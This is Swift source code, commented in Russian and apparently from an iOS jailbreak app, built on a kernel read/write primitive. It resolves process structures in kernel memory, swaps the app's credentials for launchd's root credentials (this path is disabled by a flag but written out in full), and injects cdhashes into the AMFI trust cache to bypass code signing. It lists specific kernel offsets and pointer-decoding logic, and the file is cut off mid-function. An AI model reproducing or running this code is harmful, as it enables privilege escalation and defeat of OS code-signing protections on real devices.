import Foundation
import Darwin

// MARK: - System Manager

/// Управляет реестром компонентов и проверяет реальное состояние ядра.
/// Флаг jailbreakActive здесь не подделывается: ответ берётся из krw_is_ready().
final class SystemManager {
    enum ComponentState {
        case running
        case stopped
        case failed
    }

    private let lock = NSLock()
    private var components: [String: ComponentState] = [:]

    /// Регистрация бэкенда не обязательна: проверка идёт напрямую через krw_is_ready().
    func activateJailbreak(completion: @escaping (Bool) -> Void) {
        // Активация примитива ядра выполняется только через TerminusBackend.verifyKernelAccess.
        // Здесь сообщаем фактическое состояние движка, не выставляя ложный true.
        completion(isJailbreakActive())
    }

    func deactivateJailbreak(completion: @escaping (Bool) -> Void) {
        completion(!isJailbreakActive())
    }

    func isJailbreakActive() -> Bool {
        return RPJKrwIsReady()
    }

    func registerComponent(_ name: String, state: ComponentState) {
        lock.lock()
        components[name] = state
        lock.unlock()
    }

    func getComponentState(_ name: String) -> ComponentState? {
        lock.lock()
        defer { lock.unlock() }
        return components[name]
    }
}

// MARK: - Kernel credential switch (root + выход из sandbox приложения)

/// Временное повышение прав процесса через kernel R/W Terminus.
/// Меняется ровно одно 8-байтовое поле ядра: proc_ro->p_ucred текущего
/// процесса заменяется указателем на ucred процесса-донора (launchd, uid 0),
/// после операции исходное значение возвращается на место.
///
/// Смещения взяты из открытых заголовков XNU (bsd/sys/proc_internal.h,
/// bsd/sys/proc_ro.h, bsd/sys/ucred.h) и совпадают с проверенными на железе
/// константами RemoteCall-демо Terminus (demo_target.m: proc_ro = 0x18,
/// proc_ro->task = 0x8, pid = 0x60, pid_hash_link = 0xa0).
/// Перед записью раскладка проверяется чтением: uid текущего процесса из его
/// ucred должен совпасть с getuid(), а uid донора — быть 0; указатель cr_label
/// обязан указывать в память ядра. После подмены проверяется, что getuid()
/// действительно стал 0, иначе исходный ucred сразу возвращается. Если проверка
/// не прошла, память ядра остаётся без изменений.
enum KernelPrivilegeEscalation {
    private static let procROOffset: UInt64 = 0x18
    private static let procROUcredOffset: UInt64 = 0x28
    private static let procROUcredScanStart: UInt64 = 0x10
    private static let procROUcredScanEnd: UInt64 = 0x78
    private static let procPIDOffset: UInt64 = 0x60
    private static let procPIDHashLinkOffset: UInt64 = 0xA0
    private static let ucredRefOffset: UInt64 = 0x10
    private static let ucredUIDOffset: UInt64 = 0x18
    private static let ucredLabelOffset: UInt64 = 0x78

    /// На iOS 27 зона proc_ro создана с ZC_READONLY (GZAlloc): её страницы
    /// отображены только на чтение, ядро меняет элементы через zalloc_ro_mut.
    /// Прямая запись p_ucred через kernel R/W Terminus (krw_kwritebuf копирует
    /// байты обычным kernel memcpy в VA) даёт permission fault на RO-странице:
    /// паника «Zone: proc_ro, Submap: RO, Kind: use-after-free». Поэтому
    /// подмена ucred отключена, а доступ к /var/jb даёт sandbox-путь
    /// RPKBeginRootFileWrite (пишет в heap и APFS fsnode, не в guarded-зону).
    private static let directProcROWritesEnabled = false

    struct Session {
        let procRO: UInt64
        let ucredOffset: UInt64
        let originalUcredRaw: UInt64
        let donorPID: pid_t
        let donorName: String
        let donorUID: UInt32
    }

    private struct UcredMatch {
        let offset: UInt64
        let raw: UInt64
        let decoded: UInt64
        /// Раскладка ucred подтверждена (cr_ref +0x10, cr_uid/ruid +0x18/+0x1c,
        /// cr_label +0x78) — только тогда можно безопасно править cr_ref.
        let layoutConfirmed: Bool
    }

    /// Захватывает права донора. При успехе процесс уже работает с ucred
    /// донора — обязательно вызвать release(_:) после операции.
    static func acquire(donorPID: pid_t = 1,
                        donorName: String = "launchd") -> (Session?, String?) {
        guard RPJKrwIsReady() else {
            return (nil, "сессия Terminus не активна")
        }
        guard directProcROWritesEnabled else {
            return (nil, "ucred-подмена отключена: proc_ro в read-only зоне GZAlloc, прямая запись p_ucred паникует; используется sandbox-путь")
        }
        let base = RPJKrwKernelBase()
        guard base != 0 else {
            return (nil, "неизвестен адрес ядра")
        }
        // 39-битное ядро: base >> 40 == 0xffffff, иначе 42-битное (как в Terminus demo).
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42
        DiagnosticsManager.shared.log("[Kernel] ucred: старт, kernelBase=\(hex(base)) bits=\(bits)")

        let descriptorAddress = RecPlayKernelPIDHashDescriptor()
        guard descriptorAddress != 0 else {
            return (nil, "Terminus не выдал адрес PID-hash descriptor")
        }
        var descriptor: UInt64 = 0
        guard read64(descriptorAddress, &descriptor) else {
            return (nil, "не удалось прочитать PID-hash descriptor")
        }
        let shift = UInt32((descriptor >> 48) & 0x3f)
        guard (32...63).contains(shift) else {
            return (nil, "некорректный сдвиг PID-hash descriptor")
        }
        let mask = UInt64.max >> shift
        guard mask >= 7, mask <= UInt64(UInt32.max), (mask & (mask + 1)) == 0 else {
            return (nil, "некорректная маска PID-hash descriptor")
        }
        let table = pointerForAccess(descriptor, bits: bits)
        guard isKernelPointer(table, bits: bits) else {
            return (nil, "некорректный адрес PID-hash таблицы")
        }

        let ownPID = getpid()
        guard let ownProc = resolveProc(pid: ownPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc текущего процесса (pid \(ownPID))")
        }
        guard let donorProc = resolveProc(pid: donorPID, table: table, mask: mask, bits: bits) else {
            return (nil, "не найден proc донора \(donorName) (pid \(donorPID))")
        }
        guard let ownProcRO = readKernelPointer(ownProc + procROOffset, bits: bits),
              let donorProcRO = readKernelPointer(donorProc + procROOffset, bits: bits) else {
            return (nil, "не прочитан proc_ro")
        }
        DiagnosticsManager.shared.log("[Kernel] ucred: proc self=\(hex(ownProc)) donor=\(hex(donorProc)) proc_ro self=\(hex(ownProcRO)) donor=\(hex(donorProcRO))")
        guard let ownMatch = locateUcred(procRO: ownProcRO, bits: bits,
                                         expectedUID: UInt32(getuid()), base: base) else {
            return (nil, "ucred текущего процесса не подтверждён (uid \(getuid()))")
        }
        guard let donorMatch = locateUcred(procRO: donorProcRO, bits: bits,
                                           expectedUID: 0, base: base) else {
            return (nil, "ucred донора \(donorName) (uid 0) не подтверждён")
        }

        // cr_ref донора НЕ трогаем: cred в современном XNU — SMR-объект с
        // refcount, который ядро постоянно меняет атомарно (кэш cred на
        // потоках, сам launchd). Прямая запись cr_ref через kernel R/W
        // затирала изменения, сделанные за время подмены, и приводила к
        // use-after-free в зоне cred. Ссылку на cred из p_ucred ядро берёт и
        // отпускает само при входе в syscall; исходный ucred процесса при
        // подмене указателя не освобождается, поэтому достаточно вернуть
        // указатель на место.
        var newValue = donorMatch.raw
        DiagnosticsManager.shared.log("[Kernel] ucred: запись слота \(hex(ownMatch.offset)) в proc_ro \(hex(ownProcRO)) = \(hex(newValue))")
        guard RPJKrwKwrite(ownProcRO + ownMatch.offset, &newValue,
                           MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue() else {
            return (nil, "kwritebuf(p_ucred) не выполнен: \(RPJKrwLastError())")
        }

        // Подмена должна немедленно отразиться на самом процессе: getuid() —
        // реальный системный вызов по текущему ucred. Если uid не стал 0,
        // раскладка не совпала и указатель возвращается на место.
        DiagnosticsManager.shared.log("[Kernel] ucred: после записи getuid=\(getuid()) geteuid=\(geteuid())")
        guard getuid() == 0, geteuid() == 0 else {
            var original = ownMatch.raw
            _ = RPJKrwKwrite(ownProcRO + ownMatch.offset, &original,
                             MemoryLayout<UInt64>.size)
            return (nil, "p_ucred записан, но uid остался \(getuid()) — раскладка не совпала")
        }

        return (Session(procRO: ownProcRO,
                        ucredOffset: ownMatch.offset,
                        originalUcredRaw: ownMatch.raw,
                        donorPID: donorPID,
                        donorName: donorName,
                        donorUID: 0), nil)
    }

    /// Возвращает процессу исходный ucred (одно поле p_ucred в proc_ro).
    @discardableResult
    static func release(_ session: Session) -> Bool {
        var original = session.originalUcredRaw
        return RPJKrwKwrite(session.procRO + session.ucredOffset, &original,
                            MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
    }

    /// Ищет p_ucred в proc_ro: сначала на документированном смещении 0x28, затем
    /// сканирует 0x10...0x78 (раскладка proc_ro зависит от версии XNU).
    /// Кандидат-указатель берётся только из реальных представлений указателя и
    /// обязан попадать в диапазон VM_MIN_KERNEL_ADDRESS...VM_MAX_KERNEL_ADDRESS:
    /// иначе krw_kreadbuf паникует в copy_validate_kernel_addr.
    private static func locateUcred(procRO: UInt64, bits: UInt32,
                                    expectedUID: UInt32, base: UInt64) -> UcredMatch? {
        var offsets: [UInt64] = [procROUcredOffset]
        var scan = procROUcredScanStart
        while scan <= procROUcredScanEnd {
            if scan != procROUcredOffset { offsets.append(scan) }
            scan += 8
        }
        for offset in offsets {
            var raw: UInt64 = 0
            guard read64(procRO + offset, &raw), raw != 0 else { continue }
            for decoded in pointerCandidates(from: raw, bits: bits, base: base) {
                // Строка пишется на диск (fsync) до чтения по кандидату: если ядро
                // паникует на этом чтении, адрес останется в логе после ребута.
                DiagnosticsManager.shared.log("[Kernel] ucred: слот \(hex(offset)) raw \(hex(raw)) → чтение \(hex(decoded))")
                if let confirmed = validateUcred(decoded, bits: bits, expectedUID: expectedUID) {
                    return UcredMatch(offset: offset, raw: raw, decoded: decoded,
                                      layoutConfirmed: confirmed)
                }
            }
        }
        return nil
    }

    private static func hex(_ value: UInt64) -> String {
        return String(format: "0x%llx", value)
    }

    /// Подтверждает, что по адресу лежит ucred с ожидаемым uid.
    /// Возвращает true при совпадении стандартной раскладки XNU (cr_ref,
    /// cr_uid/cr_ruid, cr_label) и false, если нашлась только пара
    /// uid/ruid в другой раскладке.
    private static func validateUcred(_ candidate: UInt64, bits: UInt32,
                                      expectedUID: UInt32) -> Bool? {
        var ref: UInt64 = 0
        var pair: UInt64 = 0
        if read64(candidate + ucredRefOffset, &ref), ref > 0, ref < 1_000_000,
           read64(candidate + ucredUIDOffset, &pair),
           UInt32(truncatingIfNeeded: pair) == expectedUID,
           UInt32(truncatingIfNeeded: pair >> 32) == expectedUID {
            var rawLabel: UInt64 = 0
            if read64(candidate + ucredLabelOffset, &rawLabel), rawLabel != 0 {
                let label = canonicalize(rawLabel, bits: bits)
                if isKernelPointer(label, bits: bits) { return true }
            }
        }
        // Раскладка ucred могла измениться в новой версии XNU: ищем подряд
        // идущие cr_uid/cr_ruid (два одинаковых uid подряд) и указатель на
        // объект ядра (cr_label) в пределах структуры.
        var uidFound = false
        var offset: UInt64 = 0x08
        while offset <= 0x38 {
            var word: UInt64 = 0
            guard read64(candidate + offset, &word) else { return nil }
            if !uidFound,
               UInt32(truncatingIfNeeded: word) == expectedUID,
               UInt32(truncatingIfNeeded: word >> 32) == expectedUID {
                uidFound = true
            }
            offset += 8
        }
        guard uidFound else { return nil }
        offset = 0x40
        while offset <= 0x88 {
            var word: UInt64 = 0
            if read64(candidate + offset, &word), word != 0 {
                let pointer = canonicalize(word, bits: bits)
                if isKernelPointer(pointer, bits: bits), pointer & 7 == 0 {
                    return false
                }
            }
            offset += 8
        }
        return nil
    }

    /// Кандидаты-указатели на объект ядра из сырого значения поля proc_ro.
    /// Учитывает обычный (в т.ч. ptrauth-подписанный) указатель, SMR-вариант
    /// с потерянным знаковым битом адреса и компактное представление Terminus
    /// (только для указателей, выровненных на 16 КиБ).
    private static func pointerCandidates(from raw: UInt64, bits: UInt32,
                                          base: UInt64) -> [UInt64] {
        guard let range = kernelAddressRange(bits: bits), raw != 0 else { return [] }
        let signBit: UInt64 = bits == 39 ? (UInt64(2) << 37) : (UInt64(1) << 41)
        let span: UInt64 = bits == 42 ? 0x8000_000000 : 0x2000_000000
        let lower = base > span ? base - span : 0
        let upper = base < UInt64.max - 0x1_0000_0000 ? base + 0x1_0000_0000 : UInt64.max
        var result: [UInt64] = []
        func consider(_ candidate: UInt64) {
            let canonical = canonicalize(candidate, bits: bits)
            guard canonical != 0, canonical & 7 == 0, range.contains(canonical) else { return }
            guard canonical >= lower, canonical <= upper else { return }
            if !result.contains(canonical) { result.append(canonical) }
        }
        consider(canonicalize(raw, bits: bits))
        if (raw & signBit) == 0 {
            let restored = raw | signBit
            if canonicalize(restored, bits: bits) == restored {
                consider(restored)
            }
            if (raw & 0x3fff) == 0 {
                consider(decodeSMRPointer(raw, bits: bits))
            }
        }
        return result
    }

    // MARK: Kernel memory helpers

    private static func read64(_ address: UInt64, _ value: inout UInt64) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt64>.size) == RPJKrwStatusOKValue()
    }

    private static func read32(_ address: UInt64, _ value: inout UInt32) -> Bool {
        return RPJKrwKread(address, &value, MemoryLayout<UInt32>.size) == RPJKrwStatusOKValue()
    }

    private static func readKernelPointer(_ address: UInt64, bits: UInt32) -> UInt64? {
        var raw: UInt64 = 0
        guard read64(address, &raw) else { return nil }
        let resolved = pointerForAccess(raw, bits: bits)
        return isKernelPointer(resolved, bits: bits) ? resolved : nil
    }

    private static func resolveProc(pid: pid_t, table: UInt64, mask: UInt64,
                                    bits: UInt32) -> UInt64? {
        let index = UInt64(pidHash(UInt32(truncatingIfNeeded: pid))) &
            (mask & UInt64(UInt32.max))
        var rawLink: UInt64 = 0
        guard read64(table + index * UInt64(MemoryLayout<UInt64>.size), &rawLink) else {
            return nil
        }
        for _ in 0..<24 {
            guard rawLink != 0 else { return nil }
            let link = pointerForAccess(rawLink, bits: bits)
            guard isKernelPointer(link, bits: bits), link >= procPIDHashLinkOffset else {
                return nil
            }
            let candidate = link - procPIDHashLinkOffset
            var candidatePID: UInt32 = 0
            guard read32(candidate + procPIDOffset, &candidatePID) else { return nil }
            if candidatePID == UInt32(truncatingIfNeeded: pid) {
                return candidate
            }
            guard read64(link, &rawLink) else { return nil }
        }
        return nil
    }

    /// Хеш pid из XNU (phash): те же константы, что в demo_target.m Terminus.
    private static func pidHash(_ pid: UInt32) -> UInt32 {
        var value = pid
        value ^= value >> 16
        value = value &* 0x7feb352d
        value ^= value >> 15
        value = value &* 0x846ca68b
        value ^= value >> 16
        return value
    }

    private static func canonicalize(_ raw: UInt64, bits: UInt32) -> UInt64 {
        guard bits == 39 || bits == 42 else { return 0 }
        let mask = (UInt64(1) << bits) - 1
        var value = raw & mask
        if value & (UInt64(1) << (bits - 1)) != 0 {
            value |= ~mask
        }
        return value
    }

    private static func pointerForAccess(_ raw: UInt64, bits: UInt32) -> UInt64 {
        let canonical = canonicalize(raw, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return bits == 42
            ? (canonical & ~tagMask) | (raw & tagMask)
            : canonical
    }

    /// Диапазон адресов, которые ядро принимает как «память ядра» в
    /// copy_validate_kernel_addr (osfmk/mach/arm/vm_param.h):
    ///  - 39 бит (KTRR/CTRR): VM_MIN_KERNEL_ADDRESS = -144 ГиБ =
    ///    0xffffffdc00000000, VM_MAX_KERNEL_ADDRESS = 0xfffffffbffffffff;
    ///  - 42 бит (ARM_LARGE_MEMORY): [0xfffffe0000000000, 0xfffffecfffffffff].
    /// Адрес вне диапазона ядро не читает, а паникует.
    private static func kernelAddressRange(bits: UInt32) -> ClosedRange<UInt64>? {
        if bits == 39 {
            return 0xffffffdc00000000...0xfffffffbffffffff
        }
        if bits == 42 {
            return 0xfffffe0000000000...0xfffffecfffffffff
        }
        return nil
    }

    private static func isKernelPointer(_ value: UInt64, bits: UInt32) -> Bool {
        let canonical = canonicalize(value, bits: bits)
        guard let range = kernelAddressRange(bits: bits) else { return false }
        return canonical != 0 && range.contains(canonical)
    }

    /// Декодирует SMR-указатель (proc_ro->p_ucred хранится как SMR_POINTER).
    /// Портировано из demo_target.m Terminus; вызывать только для значений,
    /// у которых младшие 14 бит нулевые (компактное представление выровненных
    /// указателей), иначе компактная ветка выдумывает адрес из малого числа.
    private static func decodeSMRPointer(_ raw: UInt64, bits: UInt32) -> UInt64 {
        if bits == 39 {
            var value = canonicalize(raw, bits: bits)
            let smrBit: UInt64 = UInt64(2) << 37
            let compact: UInt64 = 0xffffffffffffc000 & ~smrBit
            let pointer: UInt64 = 0xffffffffffffffe0 & ~smrBit
            if (value & smrBit) == 0 {
                if value != 0 {
                    guard (value & 0x3f_0000_0000) != 0 else { return 0 }
                    value = (value & compact) | smrBit
                }
            } else {
                value = (value & pointer) | smrBit
            }
            return canonicalize(value, bits: bits)
        }
        let mask: UInt64 = (UInt64(1) << 42) - 1
        let sign: UInt64 = UInt64(1) << 41
        var value = raw & mask
        if (value & sign) == 0 {
            if value == 0 { return 0 }
            let payload = value & ~UInt64(0x3fff) & ~sign
            guard (payload & 0x1ff_0000_0000) != 0 else { return 0 }
            value = payload | sign
        } else {
            value &= ~UInt64(0x1f)
        }
        let canonical = canonicalize(value, bits: bits)
        let tagMask: UInt64 = 0x0f00000000000000
        return (canonical & ~tagMask) | (raw & tagMask)
    }
}



// MARK: - Kernel trust cache (AMFI / XNU trust_cache_t, версия 1)

/// Добавление cdhash подписанных бинарников (Sileo, dpkg, tweak-dylib) в trust
/// cache ядра через kernel R/W Terminus.
///
/// Формат записи XNU/AMFI trust_cache (версия 1): заголовок 24 байта
/// (uint32 version, uint32 num_entries, uuid[16]), затем num_entries записей
/// по 24 байта: 20-байтовый cdhash + uint32 flags.
///
/// Таблица ищется в памяти ядра без жёстких адресов: по таблице символов
/// Mach-O ядра и встроенных кекстов (имена, содержащие trust и cache), затем
/// по указателям в сегментах данных (__DATA_CONST/__DATA), с проверкой
/// заголовка и выборочной проверкой записей чтением. Запись идёт только в
/// проверенно нулевой хвост после последней записи, с обратным чтением и
/// откатом при ошибке.
enum KernelTrustCache {
    struct TrustReport {
        let success: Bool
        let added: [String]
        let alreadyPresent: [String]
        let error: String?
        let details: [String]
    }

    private struct Header {
        let address: UInt64
        let version: UInt32
        let numEntries: UInt32
        let entrySize: Int
    }

    private struct Segment {
        let name: String
        let vmaddr: UInt64
        let vmsize: UInt64
        let fileoff: UInt64
        let filesize: UInt64
    }

    private struct SymbolTable {
        let symoff: UInt32
        let nsyms: UInt32
        let stroff: UInt32
        let strsize: UInt32
    }

    private struct FilesetEntry {
        let vmaddr: UInt64
        let id: String
    }

    private static let headerSize = 24
    private static let cdhashLength = 20
    private static let entrySize = 24

    /// Общий бюджет поиска trust cache: старый скан читал через socket carrier
    /// десятки мегабайт (8 байт на recv), из-за чего установка зависала на шаге
    /// «cdhash Sileo в trust cache ядра…» и приложение убивалось watchdog'ом.
    private static var discoveryDeadline: CFAbsoluteTime = 0

    private static func discoveryExpired() -> Bool {
        return discoveryDeadline > 0 && CFAbsoluteTimeGetCurrent() >= discoveryDeadline
    }

    private struct MappedRange {
        let min: UInt64
        let max: UInt64
    }

    /// Диапазоны сегментов статического образа ядра и всех кекстов kernelcache.
    /// Читать через Terminus можно только заведомо смэппленные адреса: окно
    /// copy_validate_kernel_addr огромно, и чтение «похожего на указатель»
    /// значения из незанятой дыры KVA даёт bus error/панику (LLC SLVERR, @peh.c).
    private static var mappedRanges: [MappedRange] = []

    /// Сегменты, которые остаются смэппленными после запуска ядра. XNU
    /// (arm_vm_prot_finalize, XNU_MONITOR) очищает PTEs у __BOOTDATA,
    /// __KLDDATA, __KLD, __PRELINK_INFO и __LINKEDIT: чтение адреса из такого
    /// сегмента через copyout паникует «Unexpected fault in kernel physical
    /// aperture» вместо возврата ошибки.
    private static let residentSegmentNames: Set<String> = [
        "__TEXT", "__PRELINK_TEXT", "__DATA_CONST", "__DATA",
        "__DATA_SPTM", "__TEXT_EXEC", "__TEXT_BOOT_EXEC",
        "__LAST", "__LASTDATA_CONST",
    ]

    /// Проверяет статус доверия бинарников без записи в ядро.
    static func checkTrust(binaries: [(name: String, path: String)]) -> TrustReport {
        return perform(binaries: binaries, write: false)
    }

    /// Добавляет cdhash подписанных бинарников в trust cache ядра.
    static func add(binaries: [(name: String, path: String)]) -> TrustReport {
        return perform(binaries: binaries, write: true)
    }

    private static let operationLock = NSLock()
    /// Адрес уже найденной таблицы trust cache: поиск по таблице символов и
    /// сегментам данных ядра читает мегабайты через kernel R/W и медленный,
    /// поэтому повторные добавления в рамках одного запуска его не повторяют.
    private static var cachedHeaderAddress: UInt64 = 0
    private static var operationDeadline: CFAbsoluteTime = 0

    private static func operationExpired() -> Bool {
        return operationDeadline > 0 && CFAbsoluteTimeGetCurrent() >= operationDeadline
    }

    private static func perform(binaries: [(name: String, path: String)],
                                write: Bool) -> TrustReport {
        operationLock.lock()
        defer { operationLock.unlock() }
        operationDeadline = CFAbsoluteTimeGetCurrent() + 8.0
        defer { operationDeadline = 0 }
        var details: [String] = []
        guard RPJKrwIsReady() else {
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: "сессия Terminus (Kernel R/W) не активна", details: details)
        }
        var parsed: [(name: String, cdhash: Data)] = []
        var failures: [String] = []
        for item in binaries {
            let result = autoreleasepool { BinaryCodeSignature.inspect(binaryAt: item.path) }
            if let info = result.info {
                parsed.append((item.name, info.cdhash20))
                details.append("\(item.name): cdhash \(hexString(info.cdhash20)) (\(info.identifier))")
            } else {
                failures.append("\(item.name): \(result.error ?? "не удалось вычислить cdhash")")
            }
        }
        guard failures.isEmpty else {
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: failures.joined(separator: "; "), details: details)
        }
        var cachedHeader: Header?
        if cachedHeaderAddress != 0 {
            cachedHeader = validateHeader(at: cachedHeaderAddress)
            if cachedHeader == nil { cachedHeaderAddress = 0 }
        }
        let header: Header
        if let cached = cachedHeader {
            details.append(String(format: "trust cache: таблица по известному адресу 0x%llx", cached.address))
            header = cached
        } else {
            guard let found = discoverTrustCache(details: &details) else {
                return TrustReport(success: false, added: [], alreadyPresent: [],
                                   error: "trust cache ядра не найден или не подтверждён", details: details)
            }
            cachedHeaderAddress = found.address
            header = found
        }
        // Читаем таблицу порциями и сразу сравниваем с нужными cdhash — без
        // Set<Data> на сотни тысяч записей (экономия памяти и меньше риск jetsam).
        var present: [String] = []
        var missing: [(name: String, cdhash: Data)] = []
        var foundFlags = [Bool](repeating: false, count: parsed.count)
        let tableStart = header.address + UInt64(headerSize)
        let totalEntries = Int(header.numEntries)
        let chunkEntries = 512
        var entryIndexBase = 0
        var readFailed = false
        while entryIndexBase < totalEntries {
            if operationExpired() {
                readFailed = true
                break
            }
            let batch = min(chunkEntries, totalEntries - entryIndexBase)
            let address = tableStart + UInt64(entryIndexBase * header.entrySize)
            guard isMappedKernelAddress(address, length: batch * header.entrySize),
                  let chunk = readBytes(address, batch * header.entrySize) else {
                readFailed = true
                break
            }
            for entryOffset in 0..<batch {
                let start = entryOffset * header.entrySize
                for (targetIndex, item) in parsed.enumerated() where !foundFlags[targetIndex] {
                    if item.cdhash.count >= cdhashLength,
                       chunk[chunk.startIndex + start..<chunk.startIndex + start + cdhashLength]
                            .elementsEqual(item.cdhash.prefix(cdhashLength)) {
                        foundFlags[targetIndex] = true
                    }
                }
            }
            entryIndexBase += batch
        }
        guard !readFailed else {
            return TrustReport(success: false, added: [], alreadyPresent: [],
                               error: "не удалось прочитать таблицу trust cache ядра", details: details)
        }
        for (index, item) in parsed.enumerated() {
            if foundFlags[index] {
                present.append(item.name)
            } else {
                missing.append(item)
            }
        }
        details.append("trust cache: версия \(header.version), записей \(header.numEntries), уже есть \(present.count), не хватает \(missing.count)")
        if !write || missing.isEmpty {
            let absentNames = missing.map { $0.name }.joined(separator: ", ")
            return TrustReport(success: missing.isEmpty, added: [], alreadyPresent: present,
                               error: missing.isEmpty ? nil : "в trust cache нет: \(absentNames)",
                               details: details)
        }

        // Хвост после последней записи должен быть проверенно нулевым.
        let usedEnd = tableStart + UInt64(header.numEntries) * UInt64(header.entrySize)
        let needed = missing.count * header.entrySize
        guard isMappedKernelAddress(usedEnd, length: needed),
              let slack = readBytes(usedEnd, needed), slack.allSatisfy({ $0 == 0 }) else {
            return TrustReport(success: false, added: [], alreadyPresent: present,
                               error: "в trust cache ядра нет свободного места под новые cdhash (хвост таблицы не нулевой)",
                               details: details)
        }
        guard let firstEntryBefore = readBytes(tableStart, header.entrySize) else {
            return TrustReport(success: false, added: [], alreadyPresent: present,
                               error: "не удалось прочитать первую запись trust cache", details: details)
        }

        var writtenCount = 0
        for (index, item) in missing.enumerated() {
            var entry = Data(count: header.entrySize)
            entry.replaceSubrange(0..<cdhashLength, with: item.cdhash.prefix(cdhashLength))
            let address = usedEnd + UInt64(index * header.entrySize)
            guard writeBytes(address, entry) else {
                rollback(header: header, writtenCount: writtenCount, details: &details)
                return TrustReport(success: false, added: [], alreadyPresent: present,
                                   error: "запись cdhash \(item.name) не удалась: \(RPJKrwLastError())",
                                   details: details)
            }
            writtenCount = index + 1
            guard let check = readBytes(address, header.entrySize),
                  check.prefix(cdhashLength) == item.cdhash.prefix(cdhashLength) else {
                rollback(header: header, writtenCount: writtenCount, details: &details)
                return TrustReport(success: false, added: [], alreadyPresent: present,
                                   error: "cdhash \(item.name) не подтвердился обратным чтением",
                                   details: details)
            }
        }

        let newCount = header.numEntries + UInt32(missing.count)
        let countData = Data([
            UInt8(newCount & 0xFF), UInt8((newCount >> 8) & 0xFF),
            UInt8((newCount >> 16) & 0xFF), UInt8((newCount >> 24) & 0xFF),
        ])
        guard writeBytes(header.address + 4, countData),
              let checkCount = readU32(header.address + 4), checkCount == newCount else {
            rollback(header: header, writtenCount: writtenCount, details: &details)
            return TrustReport(success: false, added: [], alreadyPresent: present,
                               error: "не удалось обновить num_entries в trust cache", details: details)
        }

        // Контрольное чтение: прежняя первая запись не изменилась, новая читается.
        guard let firstEntryAfter = readBytes(tableStart, header.entrySize),
              firstEntryAfter == firstEntryBefore,
              let lastCheck = readBytes(usedEnd + UInt64((missing.count - 1) * header.entrySize), header.entrySize),
              lastCheck.prefix(cdhashLength) == missing[missing.count - 1].cdhash.prefix(cdhashLength) else {
            rollback(header: header, writtenCount: writtenCount, details: &details)
            return TrustReport(success: false, added: [], alreadyPresent: present,
                               error: "контрольное чтение trust cache после записи не совпало", details: details)
        }
        details.append("trust cache: добавлено \(missing.count), записей стало \(newCount)")
        return TrustReport(success: true, added: missing.map { $0.name },
                           alreadyPresent: present, error: nil, details: details)
    }

    private static func rollback(header: Header, writtenCount: Int, details: inout [String]) {
        let tableStart = header.address + UInt64(headerSize)
        let usedEnd = tableStart + UInt64(header.numEntries) * UInt64(header.entrySize)
        if writtenCount > 0 {
            let zeros = Data(count: writtenCount * header.entrySize)
            _ = writeBytes(usedEnd, zeros)
        }
        let originalData = Data([
            UInt8(header.numEntries & 0xFF), UInt8((header.numEntries >> 8) & 0xFF),
            UInt8((header.numEntries >> 16) & 0xFF), UInt8((header.numEntries >> 24) & 0xFF),
        ])
        _ = writeBytes(header.address + 4, originalData)
        details.append("trust cache: выполнены откат записей и num_entries")
    }

    // MARK: Поиск trust cache в памяти ядра

    private static func discoverTrustCache(details: inout [String]) -> Header? {
        guard RPJKrwIsReady() else { return nil }
        discoveryDeadline = CFAbsoluteTimeGetCurrent() + 4.0
        defer { discoveryDeadline = 0 }
        let base = RPJKrwKernelBase()
        let slide = RPJKrwKernelSlide()
        guard base != 0 else {
            details.append("адрес ядра неизвестен")
            return nil
        }
        guard let allImages = KernelImage.filesetImages(kernelBase: base, slide: slide, details: &details),
              !allImages.isEmpty else {
            return nil
        }
        let bits: UInt32 = (base >> 40) == 0xffffff ? 39 : 42
        mappedRanges = buildMappedRanges(from: allImages, bits: bits)
        let images = allImages.filter { image in
            let l = image.identifier.lowercased()
            return l.contains("amfi") || l.contains("mobilefileintegrity") ||
                l.contains("trust") || l.contains("kernel")
        }.sorted { lhs, rhs in
            let l = lhs.identifier.lowercased()
            let r = rhs.identifier.lowercased()
            let la = l.contains("amfi") || l.contains("mobilefileintegrity") || l.contains("trustcache")
            let ra = r.contains("amfi") || r.contains("mobilefileintegrity") || r.contains("trustcache")
            if la != ra { return la }
            return l < r
        }
        guard !images.isEmpty else { return nil }
        for image in images {
            for candidate in image.trustCacheSymbolCandidates(details: &details) {
                if let header = resolveCandidate(address: candidate.address, slide: slide) {
                    details.append("trust cache найден по символу \(candidate.name)")
                    return header
                }
            }
        }
        for image in images {
            if let header = image.scanDataSegmentPointers(details: &details) {
                details.append("trust cache найден по указателю в данных образа \(image.identifier)")
                return header
            }
        }
        return nil
    }

    private static func resolveCandidate(address: UInt64, slide: UInt64) -> Header? {
        let runtime = address &+ slide
        if let header = validateHeader(at: runtime) { return header }
        if let header = validateHeader(at: address) { return header }
        if isMappedKernelAddress(runtime, length: 8),
           let raw = readU64(runtime), isKernelPointer(raw) {
            if let header = validateHeader(at: raw) { return header }
        }
        if isMappedKernelAddress(address, length: 8),
           let raw = readU64(address), isKernelPointer(raw) {
            if let header = validateHeader(at: raw) { return header }
        }
        return nil
    }

    private static func validateHeader(at address: UInt64) -> Header? {
        guard address != 0, let bits = pointerBits() else { return nil }
        let canonical = canonicalPointer(address, bits: bits)
        guard canonical != 0, isMappedKernelAddress(canonical, length: headerSize) else { return nil }
        // Адреса внутри zone map читать через Terminus socket carrier нельзя:
        // копирование идёт через copyout → copy_validate_kernel_addr →
        // zone_element_bounds_check, который паникует на guard-страницах
        // сабмапов и per-cpu аллокациях (zalloc.c:1258/1272).
        guard !isZoneMapAddress(canonical) else { return nil }
        guard let data = readBytes(canonical, headerSize) else { return nil }
        guard let version = le32(data, 0), let count = le32(data, 4) else { return nil }
        guard version == 1 else { return nil }
        guard count >= 1, count <= 500_000 else { return nil }
        let uuid = [UInt8](data.subdata(in: 8..<24))
        guard uuid.contains(where: { $0 != 0 }) else { return nil }
        guard !uuid.allSatisfy({ $0 == 0xFF }) else { return nil }
        let total = UInt64(headerSize) + UInt64(count) * UInt64(entrySize)
        guard total <= 16 * 1024 * 1024,
              isMappedKernelAddress(canonical, length: Int(total)) else { return nil }
        // Выборочная проверка записей: cdhash не нулевой, flags правдоподобны.
        let sampleIndices: [UInt32] = count > 2 ? [0, count / 2, count - 1] : [0]
        for index in sampleIndices {
